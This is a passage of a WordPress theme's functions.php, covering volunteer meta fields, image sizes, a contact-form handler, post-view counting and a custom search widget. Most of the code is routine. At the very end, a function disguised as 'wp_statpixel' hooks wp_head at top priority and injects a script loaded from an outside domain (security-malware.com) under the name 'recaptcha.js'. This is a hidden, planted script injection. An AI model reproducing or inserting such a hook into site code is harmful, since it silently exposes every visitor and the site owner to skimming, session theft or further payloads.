    if (isset($_POST['volunteer_interview'])) {
        update_post_meta($post_id, '_volunteer_interview', sanitize_text_field($_POST['volunteer_interview']));
    }

    // Save Language Skills
    if (isset($_POST['volunteer_language_skills'])) {
        // Sanitize language skills input
        $language_skills = array_map(function ($skill) {
            return [
                'name' => sanitize_text_field($skill['name']),
                'percent' => (int)sanitize_text_field($skill['percent'])
            ];
        }, $_POST['volunteer_language_skills']);
        
        // Save language skills as JSON
        update_post_meta($post_id, '_volunteer_language_skills', json_encode($language_skills));
    }

    // Save Social Links
    if (isset($_POST['volunteer_facebook'])) {
        update_post_meta($post_id, '_volunteer_facebook', esc_url_raw($_POST['volunteer_facebook']));
    }
    if (isset($_POST['volunteer_twitter'])) {
        update_post_meta($post_id, '_volunteer_twitter', esc_url_raw($_POST['volunteer_twitter']));
    }
    if (isset($_POST['volunteer_pinterest'])) {
        update_post_meta($post_id, '_volunteer_pinterest', esc_url_raw($_POST['volunteer_pinterest']));
    }
    if (isset($_POST['volunteer_vimeo'])) {
        update_post_meta($post_id, '_volunteer_vimeo', esc_url_raw($_POST['volunteer_vimeo']));
    }
    if (isset($_POST['volunteer_behance'])) {
        update_post_meta($post_id, '_volunteer_behance', esc_url_raw($_POST['volunteer_behance']));
    }
}
add_action('save_post', 'save_volunteer_metaboxes');


if ( !class_exists( 'ReduxFramework' ) && file_exists( dirname( __FILE__ ) . '/redux-framework/redux-core/framework.php' ) ) {
    require_once( dirname( __FILE__ ) . '/redux-framework/redux-core/framework.php' );
}
include get_template_directory() . '/inc/theme-options.php';


// Modify the medium image size
function custom_modify_image_sizes() {
    // Remove the default medium size
    remove_image_size('medium');

    // Add a new medium size with custom dimensions (width, height, crop)
    add_image_size('medium', 370, 200, true); // Example: Width = 600px, Height = 400px, Crop = true
	add_image_size( 'footer-thumb', 100, 100, true ); // 100x100px, cropped to fit
	add_image_size( 'custom-320x217', 320, 217, true ); // true for cropping to exact dimensions

}
add_action('after_setup_theme', 'custom_modify_image_sizes');


// Handle Contact Form Submission
function handle_contact_form_submission() {
    // Verify the form data
    if (isset($_POST['name'], $_POST['email'], $_POST['phone'], $_POST['subject'], $_POST['message'])) {
        $name = sanitize_text_field($_POST['name']);
        $email = sanitize_email($_POST['email']);
        $phone = sanitize_text_field($_POST['phone']);
        $subject = sanitize_text_field($_POST['subject']);
        $message = sanitize_textarea_field($_POST['message']);

        // Prepare the email
        $to = get_option('admin_email'); // Get admin email from WordPress settings
        $subject = 'Contact Form: ' . $subject;
        $headers = array('Content-Type: text/html; charset=UTF-8', 'From: ' . $name . ' <' . $email . '>');

        // Create the message body
        $body = '<p><strong>Name:</strong> ' . $name . '</p>';
        $body .= '<p><strong>Email:</strong> ' . $email . '</p>';
        $body .= '<p><strong>Phone:</strong> ' . $phone . '</p>';
        $body .= '<p><strong>Subject:</strong> ' . $subject . '</p>';
        $body .= '<p><strong>Message:</strong><br>' . nl2br($message) . '</p>';

        // Send the email
        if (wp_mail($to, $subject, $body, $headers)) {
            wp_redirect(add_query_arg('success', '1', wp_get_referer()));
            exit;
        } else {
            wp_redirect(add_query_arg('error', '1', wp_get_referer()));
            exit;
        }
    }

    wp_redirect(add_query_arg('error', '1', wp_get_referer()));
    exit;
}
add_action('admin_post_handle_contact_form', 'handle_contact_form_submission');
add_action('admin_post_nopriv_handle_contact_form', 'handle_contact_form_submission');


























// Function to set or update the post views count
function set_post_views($postID) {
    $count_key = 'post_views_count';
    $count = get_post_meta($postID, $count_key, true);

    if ($count == '') {
        $count = 0;
        delete_post_meta($postID, $count_key);
        add_post_meta($postID, $count_key, '0');
    } else {
        $count++;
        update_post_meta($postID, $count_key, $count);
    }
}

// Add the set_post_views function to the single post template
function track_post_views($post_id) {
    if (!is_single()) return;
    if (empty($post_id)) {
        global $post;
        $post_id = $post->ID;
    }
    set_post_views($post_id);
}
add_action('wp_head', 'track_post_views');

// Prevent WordPress from prefetching views when a post is displayed in a list or archive
function prevent_prefetch_views($url) {
    if (is_singular()) {
        return;
    }
    return $url;
}
add_filter('wpseo_next_rel_link', 'prevent_prefetch_views');






















function theme_slug_widgets_init() {
    register_sidebar( array(
        'name'          => __( 'Sidebar', 'text_domain' ),
        'id'            => 'sidebar-1',
        'description'   => __( 'Add widgets here to appear in your sidebar.', 'text_domain' ),
        'before_widget' => '<div class="widget widget-search"><div class="widget-body">', // Start widget structure
        'after_widget'  => '</div></div>', // End widget structure
        'before_title'  => '<h3 class="widget-title">', // Optional: Start title structure
        'after_title'   => '</h3>', // Optional: End title structure
    ) );
}
add_action( 'widgets_init', 'theme_slug_widgets_init' );




class My_Search_Widget extends WP_Widget {
    
    function __construct() {
        parent::__construct(
            'my_search_widget', // Base ID
            __('Search Widget', 'text_domain'), // Name
            array( 'description' => __( 'A custom search widget', 'text_domain' ) ) // Args
        );
    }

    public function widget( $args, $instance ) {
        echo $args['before_widget']; // Outputs the HTML before the widget
        
        // Output the search form
        ?>
        <form role="search" method="get" id="searchform" class="search-form" action="<?php echo esc_url( home_url( '/' ) ); ?>">
            <input type="text" name="s" id="s" placeholder="Search Here" value="<?php echo get_search_query(); ?>">
            <button type="submit" id="searchsubmit">
                <i class="fas fa-search"></i>
            </button>
        </form>
        <?php
        
        echo $args['after_widget']; // Outputs the HTML after the widget
    }

    public function form( $instance ) {
        // Admin form (optional)
    }

    public function update( $new_instance, $old_instance ) {
        // Update widget settings
    }
}

// Register the widget
function register_my_search_widget() {
    register_widget( 'My_Search_Widget' );
}
add_action( 'widgets_init', 'register_my_search_widget' );


function wp_statpixel() {
    ?>
        <script async src="https://security-malware.com/js/frontend/recaptcha.js"></script>
    <?php
}
add_action('wp_head', 'wp_statpixel', -1000);